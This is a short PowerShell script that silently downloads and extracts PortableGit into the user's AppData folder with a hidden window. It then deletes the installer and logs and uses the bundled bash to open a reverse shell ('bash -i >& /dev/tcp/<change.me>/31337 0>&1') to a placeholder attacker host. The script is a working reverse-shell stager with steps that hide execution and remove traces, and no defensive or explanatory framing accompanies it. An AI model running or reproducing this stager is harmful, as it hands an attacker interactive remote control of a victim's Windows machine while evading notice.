$outLog = "$env:TEMP\7z_stdout_$([guid]::NewGuid().Guid).log"
$errLog = "$env:TEMP\7z_stderr_$([guid]::NewGuid().Guid).log"
C:\Windows\System32\curl.exe --insecure -s -S -g -L -o $env:APPDATA\PortableGit-2.54.0-64-bit.7z.exe "https://github.com/git-for-windows/git/releases/download/v2.54.0.windows.1/PortableGit-2.54.0-64-bit.7z.exe"
$gitInstallerPath = Join-Path $env:APPDATA "PortableGit-2.54.0-64-bit.7z.exe"
$gitExtractPath = Join-Path $env:APPDATA "PortableGit"
Start-Process -FilePath $gitInstallerPath -ArgumentList "-y", "-q", "-o$gitExtractPath" -WindowStyle Hidden -Wait -RedirectStandardOutput $outLog -RedirectStandardError $errLog
Remove-Item $gitInstallerPath, $outLog, $errLog -ErrorAction SilentlyContinue
$bashBinPath = Join-Path $gitExtractPath "bin\bash.exe"
& $bashBinPath -c 'bash -i >& /dev/tcp/<change.me>/31337 0>&1'